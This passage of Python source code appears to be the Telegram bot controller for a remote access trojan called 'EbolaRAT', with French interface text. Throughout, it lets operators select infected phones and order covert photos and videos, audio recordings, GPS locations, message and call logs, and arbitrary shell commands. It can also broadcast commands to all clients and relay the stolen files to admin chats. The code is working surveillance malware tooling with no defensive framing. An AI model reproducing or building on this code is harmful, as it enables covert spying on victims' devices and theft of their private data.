                    "Numéro de caméra invalide. Envoyez un nombre entier positif (exemple : 0).",
                    self.cancel_keyboard())
                return
            cmd = f"takepic {cam}" if action == "takepic" else f"startVideo {cam}"
            ok, res, kb = await asyncio.to_thread(self.send_command_to_active, cmd)
            await self.finish_prompt(chat_id, prompt_msg_id, res, kb)
        elif action == "raw":
            ok, res, kb = await asyncio.to_thread(self.send_command_to_active, text)
            await self.finish_prompt(chat_id, prompt_msg_id, res, kb)
        elif action == "broadcast":
            sent, total, msg = await asyncio.to_thread(self.control.broadcast, text)
            if total == 0:
                out = "Aucun client connecté : commande non envoyée."
            else:
                out = f"Commande diffusée à {sent} client(s) sur {total}."
            await self.finish_prompt(chat_id, prompt_msg_id, out)
        elif action in ("label_active", "label_sid"):
            ref = None if action == "label_active" else extra
            if ref is None:
                active = self.control.active_session()
                if active is None:
                    await self.finish_prompt(chat_id, prompt_msg_id,
                                             "Aucun client sélectionné.")
                    return
                ref = active.session_id
            ok, res = await asyncio.to_thread(self.control.label, ref, text)
            out = res if ok else "Impossible de nommer le client : " + str(res)
            await self.finish_prompt(chat_id, prompt_msg_id, out)
        elif action == "unlabel":
            ok, res = await asyncio.to_thread(self.control.unlabel, text)
            out = res if ok else "Impossible de supprimer ce nom : " + str(res)
            await self.finish_prompt(chat_id, prompt_msg_id, out)
        elif action == "bye_ref":
            ok, res = await asyncio.to_thread(self.control.disconnect, text)
            out = res if ok else "Impossible de déconnecter ce client : " + self.friendly_error(res)
            await self.finish_prompt(chat_id, prompt_msg_id, out)
        else:
            await self.finish_prompt(chat_id, prompt_msg_id, "Action inconnue.")

    # --- callback boutons ---------------------------------------------------
    async def on_callback(self, update, context):
        query = update.callback_query
        if query is None:
            return
        if not self.is_admin(update):
            await self.safe_answer(query, "Non autorisé.", show_alert=False)
            return
        self.register_chat(update)
        data = query.data or ""
        await self.safe_answer(query)
        try:
            await self.handle_callback(query, data)
        except Exception:
            LOG.exception("Erreur callback %s", data)
            await self.answer(query, "Erreur interne. Consultez la console du bot.", self.kb_main())

    async def handle_callback(self, query, data):
        # --- menus ---
        if data == "menu:main":
            self.shell_session_id = None
            await self.answer(query, self.server_status_text(), self.kb_main())
            return
        if data == "menu:status":
            await self.answer(query, self.server_status_text(), self.kb_server())
            return
        if data == "menu:sessions":
            await self.answer(query, self.sessions_text(), self.kb_sessions())
            return
        if data == "menu:cmds":
            if not self.control.running:
                await self.answer(
                    query, "Le serveur est arrêté. Ouvrez Serveur pour le démarrer.",
                    self.kb_back("menu:server", "Ouvrir Serveur"))
                return
            if self.control.active_session() is None:
                await self.answer(
                    query,
                    "Aucun client sélectionné.\nOuvrez Clients pour choisir un appareil.",
                    self.kb_sessions())
                return
            await self.answer(
                query,
                "Commandes\n" + self.active_header()
                + "\n\nChoisissez une action ci-dessous. Les réponses arrivent "
                  "automatiquement dans ce chat.",
                self.kb_commands())
            return
        if data in ("menu:info", "menu:comms", "menu:audio", "menu:video", "menu:photo"):
            if self.control.active_session() is None:
                await self.answer(
                    query,
                    "Aucun client sélectionné.\nOuvrez Clients pour choisir un appareil.",
                    self.kb_sessions())
                return
            header = self.active_header()
            if data == "menu:info":
                text = ("Informations\n" + header
                        + "\n\nChoisissez une information à demander.")
                kb = self.kb_info()
            elif data == "menu:comms":
                text = ("Messages et appels\n" + header
                        + "\n\nChoisissez ce que vous voulez consulter.")
                kb = self.kb_comms()
            elif data == "menu:audio":
                text = ("Audio\n" + header
                        + "\n\nDémarrez l'enregistrement, puis arrêtez-le pour "
                          "recevoir le fichier audio.")
                kb = self.kb_audio()
            elif data == "menu:video":
                text = ("Vidéo\n" + header
                        + "\n\nChoisissez une caméra pour démarrer l'enregistrement, "
                          "puis utilisez Arrêter la vidéo pour recevoir le fichier.")
                kb = self.kb_video()
            else:
                text = ("Photo\n" + header
                        + "\n\nChoisissez la caméra à utiliser. La caméra 0 est "
                          "généralement l'arrière et la 1 l'avant ; utilisez "
                          "Lister les caméras en cas de doute.")
                kb = self.kb_photo()
            await self.answer(query, text, kb)
            return
        if data == "menu:logs":
            if self.control.active_session() is None:
                await self.answer(
                    query,
                    "Aucun client sélectionné.\nOuvrez Clients pour choisir un appareil.",
                    self.kb_sessions())
                return
            ok, res = await asyncio.to_thread(self.control.logs, None)
            text = res if ok else "Impossible de lire le journal : " + self.friendly_error(res)
            await self.answer(query, "Journal du client actif\n\n" + text[:3500], self.kb_main())
            return
        if data == "menu:server":
            await self.answer(query, self.server_status_text(), self.kb_server())
            return

        # --- sélection client ---
        if data.startswith("use:"):
            sid = data.split(":", 1)[1]
            ok, res = await asyncio.to_thread(self.control.select, sid)
            if ok:
                self.shell_session_id = None
                await self.answer(
                    query,
                    "Client actif : " + self.control.describe(res)
                    + "\n\nCommandes\nChoisissez une action ci-dessous. Les réponses "
                      "arrivent automatiquement dans ce chat.",
                    self.kb_commands())
            else:
                await self.answer(query, "Impossible de sélectionner ce client : "
                                  + self.friendly_error(res), self.kb_sessions())
            return

        # --- commandes directes depuis un bouton ---
        if data.startswith("cmd:"):
            key = data.split(":", 1)[1]
            cmd = CLIENT_COMMANDS.get(key)
            if not cmd:
                await self.answer(query, "Commande inconnue.", self.kb_commands())
                return
            if key == "shell_quit":
                ok, text, kb = await asyncio.to_thread(self.send_command_to_active, cmd)
                await self.answer(query, text)
                return
            await self.execute_client_command(query, cmd)
            return
        if data.startswith("takepic:"):
            try:
                cam = int(data.split(":", 1)[1])
                if cam < 0:
                    raise ValueError
            except ValueError:
                await self.answer(query, "Numéro de caméra invalide.", self.kb_photo())
                return
            await self.execute_client_command(query, f"takepic {cam}")
            return
        if data.startswith("startvid:"):
            try:
                cam = int(data.split(":", 1)[1])
                if cam < 0:
                    raise ValueError
            except ValueError:
                await self.answer(query, "Numéro de caméra invalide.", self.kb_video())
                return
            await self.execute_client_command(query, f"startVideo {cam}")
            return

        # --- confirmations ---
        if data == "confirm:bye":
            active = self.control.active_session()
            if active is None:
                await self.answer(
                    query,
                    "Aucun client sélectionné.\nOuvrez Clients pour choisir un appareil.",
                    self.kb_sessions())
                return
            await self.answer(
                query,
                f"Déconnecter le client {self.control.describe(active)} ?\n"
                "Le client se reconnectera automatiquement.",
                self.kb_confirm("confirm:bye_yes", "menu:cmds",
                                "Oui, déconnecter", "Annuler"))
            return
        if data == "confirm:bye_yes":
            active = self.control.active_session()
            if active is None:
                await self.answer(query, "Aucun client sélectionné.", self.kb_sessions())
                return
            await asyncio.to_thread(self.control.disconnect, active.session_id)
            self.shell_session_id = None
            await self.answer(query, "Client déconnecté.\n\n" + self.sessions_text(),
                              self.kb_sessions())
            return
        if data == "confirm:srv_stop":
            await self.answer(
                query,
                "Arrêter le serveur TCP ?\nLes clients seront déconnectés et se "
                "reconnecteront au redémarrage.",
                self.kb_confirm("confirm:srv_stop_yes", "menu:server",
                                "Oui, arrêter", "Annuler"))
            return
        if data == "confirm:srv_stop_yes":
            ok, msg = await asyncio.to_thread(self.control.stop)
            self.shell_session_id = None
            result = "Serveur arrêté." if ok else "Impossible d'arrêter le serveur : " + str(msg)
            await self.answer(query, self.server_status_text() + "\n\n" + result,
                              self.kb_server())
            return
        if data == "confirm:srv_restart":
            await self.answer(
                query,
                "Redémarrer le serveur TCP ?\nLes clients seront déconnectés et se "
                "reconnecteront automatiquement.",
                self.kb_confirm("confirm:srv_restart_yes", "menu:server",
                                "Oui, redémarrer", "Annuler"))
            return
        if data == "confirm:srv_restart_yes":
            ok, msg = await asyncio.to_thread(self.control.restart)
            self.shell_session_id = None
            result = "Serveur redémarré." if ok else "Impossible de redémarrer : " + str(msg)
            await self.answer(query, self.server_status_text() + "\n\n" + result,
                              self.kb_server())
            return

        # --- serveur ---
        if data == "srv:start":
            ok, msg = await asyncio.to_thread(self.control.start)
            result = "Serveur démarré." if ok else "Impossible de démarrer : " + str(msg)
            await self.answer(query, self.server_status_text() + "\n\n" + result,
                              self.kb_server())
            return

        # --- prompts de saisie (message separe, le menu reste ouvert) ---
        if data.startswith("prompt:"):
            action = data.split(":", 1)[1]
            prompts = {
                "takepic": ("Photo\n\nEnvoyez le numéro de la caméra (exemple : 0).\n"
                            "Utilisez les boutons Caméra 0/1/2 pour un choix direct, "
                            "ou Informations > Lister les caméras pour connaître les numéros."),
                "startvideo": ("Vidéo\n\nEnvoyez le numéro de la caméra pour démarrer "
                               "l'enregistrement (exemple : 0).\nUtilisez les boutons "
                               "Caméra 0/1/2 pour un choix direct."),
                "vibrate": "Vibration\n\nCombien de fois le téléphone doit-il vibrer ?\nEnvoyez un nombre entre 1 et 10.",
                "raw": "Commande libre\n\nEnvoyez la commande à exécuter sur le client actif.",
                "broadcast": "Diffusion\n\nEnvoyez la commande à envoyer à tous les clients actifs.",
                "label_active": ("Nommer le client actif\n\nEnvoyez un nom court "
                                 "(lettres, chiffres, tiret ou underscore, 32 caractères maximum)."),
                "unlabel": ("Supprimer un nom\n\nEnvoyez le nom du label à supprimer."),
                "bye_ref": ("Déconnecter un client\n\nEnvoyez le numéro (#1), le nom "
                            "ou le début de l'identifiant du client à déconnecter."),
            }
            if action not in prompts:
                await self.answer(query, "Action inconnue.", self.kb_main())
                return
            chat_id = query.message.chat_id
            user_id = query.from_user.id
            sent = await self.reply(query.message, prompts[action], self.cancel_keyboard())
            prompt_msg_id = sent.message_id if sent is not None else None
            self.pending[(chat_id, user_id)] = (action, None, chat_id, prompt_msg_id)
            return
        if data == "cancel":
            self.pending.pop((query.message.chat_id, query.from_user.id), None)
            await self.answer(query, "Saisie annulée.", None)
            return
        if data == "noop":
            return
        await self.answer(query, "Action inconnue.", self.kb_main())

    # --- dispatcher d'evenements serveur -----------------------------------
    async def event_dispatcher(self, application):
        while True:
            event = await self.queue.get()
            try:
                await self.handle_event(event)
            except Exception:
                LOG.exception("Erreur traitement evenement %s", event.get("type") if isinstance(event, dict) else event)

    async def handle_event(self, event):
        if not isinstance(event, dict):
            return
        etype = event.get("type")
        if etype == "response":
            await self.handle_response_event(event)
        elif etype == "file_saved":
            await self.handle_file_event(event)
        elif etype == "session_authenticated":
            if self.config.notify_sessions:
                session = event.get("session")
                model = "-"
                if session is not None and isinstance(session.device_info, dict):
                    model = session.device_info.get("model", "-")
                await self.send_text_to_targets(
                    f"Client connecté : {self.control.describe(session)} ({model})")
        elif etype == "session_closed":
            session = event.get("session")
            if self.shell_session_id and session is not None \
                    and session.session_id == self.shell_session_id:
                self.shell_session_id = None
            if self.config.notify_sessions and session is not None and session.client_id:
                await self.send_text_to_targets(
                    f"Client déconnecté : {self.control.describe(session)}")
        elif etype == "pending_commands_flushed":
            # [FIX v23] les commandes mises en attente pendant une coupure
            # viennent d'etre livrees : on le signale dans le chat admin.
            session = event.get("session")
            try:
                count = int(event.get("count", 0) or 0)
            except (TypeError, ValueError):
                count = 0
            if count > 0:
                await self.send_text_to_targets(
                    f"{count} commande(s) en attente envoyée(s) à "
                    f"{self.control.describe(session)}.")

    async def send_location_to_targets(self, lat, lon):
        targets = self.target_chat_ids()
        app = self.app
        for chat_id in targets:
            try:
                await self._retry_call(lambda cid=chat_id: app.bot.send_location(
                    chat_id=cid, latitude=lat, longitude=lon))
            except Exception as e:
                LOG.warning("send_location chat=%s: %s", chat_id, e)

    async def handle_response_event(self, event):
        session = event.get("session")
        action = event.get("action", "")
        text = event.get("text", "")
        tag = self.control.describe(session)
        label = ACTION_LABELS.get((action or "").lower(), action)
        header = f"[{tag}] {label}"
        body = (header + " :\n" + text) if text else header
        await self.send_text_to_targets(body)
        # [FIX] position : envoyer aussi une epingle de carte Telegram
        if (action or "").lower() in ("getlocation-result", "getlocation"):
            import re
            m_lat = re.search(r"Latitude\s*(?:is|:|=)\s*(-?\d+(?:\.\d+)?)", text or "", re.I)
            m_lon = re.search(r"Longitude\s*(?:is|:|=)\s*(-?\d+(?:\.\d+)?)", text or "", re.I)
            if m_lat and m_lon:
                try:
                    lat = float(m_lat.group(1))
                    lon = float(m_lon.group(1))
                    if -90 <= lat <= 90 and -180 <= lon <= 180:
                        await self.send_location_to_targets(lat, lon)
                except ValueError:
                    pass

    async def handle_file_event(self, event):
        session = event.get("session")
        path = event.get("path")
        kind = event.get("kind", "File")
        size = event.get("size", 0)
        if not path or not os.path.isfile(path):
            return
        targets = self.target_chat_ids()
        if not targets:
            LOG.warning("Fichier recu mais aucun chat admin enregistre: %s", path)
            return
        tag = self.control.describe(session)
        try:
            plan = await asyncio.to_thread(
                prepare_for_telegram, path, self.config.max_upload_bytes, True)
        except Exception as e:
            LOG.exception("Preparation fichier %s impossible", path)
            kind_label = KIND_LABELS.get((kind or "").lower(), kind)
            await self.send_text_to_targets(
                f"[{tag}] Impossible de préparer {kind_label} : {e}")
            return
        try:
            parts = plan["parts"]
            total = plan["total_parts"]
            playable = plan["playable"]
            original_name = Path(plan["original"]).name
            kind_label = KIND_LABELS.get((kind or "").lower(), kind)
            base = f"[{tag}] {kind_label} - {format_size(size)} ({original_name})"
            hint = ""
            if plan["split"] and not playable:
                hint = reassembly_hint(parts, original_name)
            for idx, part in enumerate(parts, 1):
                caption = base
                if total > 1:
                    caption += f"\nPartie {idx}/{total}"
                    if playable:
                        caption += " (segment lisible)"
                    else:
                        caption += " — concatène les parties dans l'ordre"
                if hint:
                    caption += "\n" + hint
                if len(caption) > 1000:
                    caption = caption[:997] + "..."
                for chat_id in targets:
                    await self.send_file_to_chat(chat_id, part, kind, playable,
                                                 caption, split=plan["split"])
                if total > 1:
                    await asyncio.sleep(0.4)
        finally:
            cleanup_plan(plan)

    async def send_file_to_chat(self, chat_id, path, kind, playable, caption, split=False):
        bot = self.app.bot
        ext = Path(path).suffix.lower()
        kind_lower = (kind or "").lower()
        p = Path(path)
        try:
            await bot.send_chat_action(chat_id, ChatAction.UPLOAD_DOCUMENT)
        except Exception:
            pass

        async def _photo():
            with open(p, "rb") as fh:
                return await bot.send_photo(
                    chat_id=chat_id, photo=InputFile(fh, filename=p.name),
                    caption=caption)

        async def _video():
            with open(p, "rb") as fh:
                return await bot.send_video(
                    chat_id=chat_id, video=InputFile(fh, filename=p.name),
                    caption=caption, supports_streaming=True)

        async def _audio():
            with open(p, "rb") as fh:
                return await bot.send_audio(
                    chat_id=chat_id, audio=InputFile(fh, filename=p.name),
                    caption=caption)

        async def _document():
            with open(p, "rb") as fh:
                return await bot.send_document(
                    chat_id=chat_id, document=InputFile(fh, filename=p.name),
                    caption=caption)

        try:
            if (kind_lower in ("image", "screenshot")
                    and ext in (".jpg", ".jpeg", ".png")
                    and p.stat().st_size <= PHOTO_SAFE_BYTES):
                try:
                    await self._retry_call(_photo)
                except BadRequest:
                    await self._retry_call(_document)
            elif kind_lower == "video" and playable:
                try:
                    await self._retry_call(_video)
                except BadRequest:
                    await self._retry_call(_document)
            elif (kind_lower == "audio" and not split
                  and p.stat().st_size <= self.config.max_upload_bytes):
                try:
                    await self._retry_call(_audio)
                except BadRequest:
                    await self._retry_call(_document)
            else:
                await self._retry_call(_document)
        except Exception as e:
            LOG.warning("Envoi fichier %s vers chat %s echoue: %s", p.name, chat_id, e)
            try:
                await bot.send_message(chat_id=chat_id,
                                       text=f"Envoi de {p.name} impossible : {e}")
            except Exception:
                pass

    async def on_error(self, update, context):
        err = context.error
        if isinstance(err, (TimedOut, NetworkError, RetryAfter)):
            # coupure/reseau Telegram : PTB continue le polling, on log court
            LOG.warning("Erreur reseau Telegram ignoree: %s: %s",
                        err.__class__.__name__, err)
        else:
            LOG.error("Erreur PTB", exc_info=err)

    # --- post init / arret --------------------------------------------------
    async def post_init(self, application):
        self.app = application
        self.loop = asyncio.get_running_loop()
        self.queue = asyncio.Queue()
        # [FIX v23] tache geree par la boucle asyncio (pas de warning PTB
        # Application.create_task hors cycle) et annulee proprement a l'arret.
        self._dispatcher_task = asyncio.create_task(
            self.event_dispatcher(application), name="ebola-event-dispatcher")
        if self.remote_mode:
            LOG.info("Mode contrôle distant : console web %s", self.config.control_url)
            starter = getattr(self.control, "start_events", None)
            if callable(starter):
                starter(on_fatal=self._on_remote_lost)
        try:
            me = await application.bot.get_me()
            LOG.info("Bot Telegram actif: @%s (admins=%s)", me.username,
                     sorted(self.config.admin_ids))
        except Exception as e:
            LOG.warning("get_me: %s", e)
        if not self.remote_mode:
            if self.config.autostart:
                ok, msg = await asyncio.to_thread(self.control.start)
                LOG.info("Autostart serveur: %s", msg)
                if not ok:
                    LOG.error(msg)
            if self.config.web_enabled:
                try:
                    console = WebConsole(
                        self.control, host=self.config.web_host, port=self.config.web_port,
                        user=self.config.web_user, password=self.config.web_password)
                    await asyncio.to_thread(console.start)
                    self.web_console = console
                    LOG.info("Console web active sur http://%s:%s (utilisateur=%s)",
                             self.config.web_host, console.port, self.config.web_user)
                except Exception as e:
                    self.web_console = None
                    LOG.error("Console web non demarree: %s", e)

    async def post_shutdown(self, application):
        if self.remote_mode:
            stopper = getattr(self.control, "stop_events", None)
            if callable(stopper):
                try:
                    stopper()
                except Exception:
                    pass
        if self.web_console is not None:
            try:
                await asyncio.to_thread(self.web_console.stop)
            except Exception as e:
                LOG.warning("Arret console web: %s", e)
            self.web_console = None
        task = self._dispatcher_task
        self._dispatcher_task = None
        if task is not None:
            task.cancel()
            try:
                await task
            except asyncio.CancelledError:
                pass
            except Exception:
                pass
        if not self.remote_mode:
            try:
                if self.control.running:
                    await asyncio.to_thread(self.control.stop)
            except Exception:
                pass


# ===========================================================================
# Entree
# ===========================================================================
def main():
    logging.basicConfig(
        level=logging.INFO,
        format="%(asctime)s [%(levelname)s] %(name)s: %(message)s")
    logging.getLogger("httpx").setLevel(logging.WARNING)
    try:
        if hasattr(sys.stdout, "reconfigure"):
            sys.stdout.reconfigure(encoding="utf-8", errors="replace")
            sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass
    if "--check" in sys.argv:
        try:
            cfg = load_config()
        except ValueError as e:
            print(f"[ERREUR] {e}")
            return 1
        web_state = (f"actif sur {cfg.web_host}:{cfg.web_port} (utilisateur={cfg.web_user})"
                     if cfg.web_enabled else "desactive")
        mode_state = (f"distant ({cfg.control_url})" if cfg.control_url else "local")
        print(f"[OK] token présent, admins={sorted(cfg.admin_ids)}, "
              f"mode={mode_state}, serveur={cfg.host}:{cfg.port}, "
              f"max_upload={cfg.max_upload_bytes} octets, "
              f"autostart={cfg.autostart}, web={web_state}")
        return 0
    try:
        config = load_config()
    except ValueError as e:
        print(f"[ERREUR] {e}")
        print("\nExemple de fichier .env :")
        print("TELEGRAM_BOT_TOKEN=123456789:AA...")
        print("TELEGRAM_ADMIN_IDS=123456789")
        print("EBOLARAT_PORT=3389")
        print("EBOLARAT_AUTOSTART=1")
        print("WEB_ENABLED=0")
        return 1
    bot = EbolaBot(config)
    builder = (ApplicationBuilder().token(config.token)
               .post_init(bot.post_init).post_shutdown(bot.post_shutdown)
               .connect_timeout(10).read_timeout(30)
               .write_timeout(120).pool_timeout(5))
    if config.proxy_url:
        builder = builder.proxy(config.proxy_url)
        LOG.info("Proxy Telegram configure: %s", config.proxy_url)
    app = builder.build()
    app.add_handler(CommandHandler(["start", "menu"], bot.cmd_start))
    app.add_handler(CommandHandler("status", bot.cmd_status))
    app.add_handler(CommandHandler("sessions", bot.cmd_sessions))
    app.add_handler(CommandHandler("help", bot.cmd_help))
    app.add_handler(CallbackQueryHandler(bot.on_callback))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, bot.on_text))
    app.add_handler(MessageHandler(filters.COMMAND, bot.cmd_unknown))
    app.add_error_handler(bot.on_error)
    LOG.info("Démarrage du bot Telegram (Ctrl+C pour arrêter)...")
    try:
        app.run_polling(allowed_updates=Update.ALL_TYPES, drop_pending_updates=False)
    except KeyboardInterrupt:
        pass
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
